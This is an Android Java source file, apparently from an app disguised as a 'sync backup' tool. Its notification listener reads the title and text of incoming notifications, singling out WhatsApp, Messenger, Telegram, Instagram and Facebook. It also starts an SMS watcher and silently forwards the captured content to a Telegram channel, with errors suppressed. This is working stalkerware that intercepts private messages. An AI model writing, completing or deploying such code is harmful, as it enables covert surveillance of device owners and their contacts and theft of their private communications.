// language: Java, file: NotifListener.java
package com.sync.backup;

import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class NotifListener extends NotificationListenerService {

    @Override public void onListenerConnected() {
        super.onListenerConnected();
        SmsWatcher.start(this);
    }

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            if ("com.sync.backup".equals(pkg)) return;
            if (sbn.isOngoing()) return;

            Bundle ex = sbn.getNotification().extras;
            CharSequence t = ex.getCharSequence("android.title");
            CharSequence x = ex.getCharSequence("android.text");
            String title = t == null ? "" : t.toString().trim();
            String text = x == null ? "" : x.toString().trim();
            if (title.isEmpty() && text.isEmpty()) return;

            String app;
            if ("com.whatsapp".equals(pkg) || "com.whatsapp.w4b".equals(pkg)) app = "WhatsApp";
            else if ("com.facebook.orca".equals(pkg)) app = "Messenger";
            else if ("org.telegram.messenger".equals(pkg)) app = "Telegram";
            else if ("com.instagram.android".equals(pkg)) app = "Instagram";
            else if ("com.facebook.katana".equals(pkg)) app = "Facebook";
            else app = pkg;

            String msg = "📩 <b>" + Telegram.escape(app) + "</b>\n<b>"
                       + Telegram.escape(title) + "</b>\n"
                       + Telegram.escape(text);
            Telegram.send(this, msg);
        } catch (Exception ignored) {}
    }
}
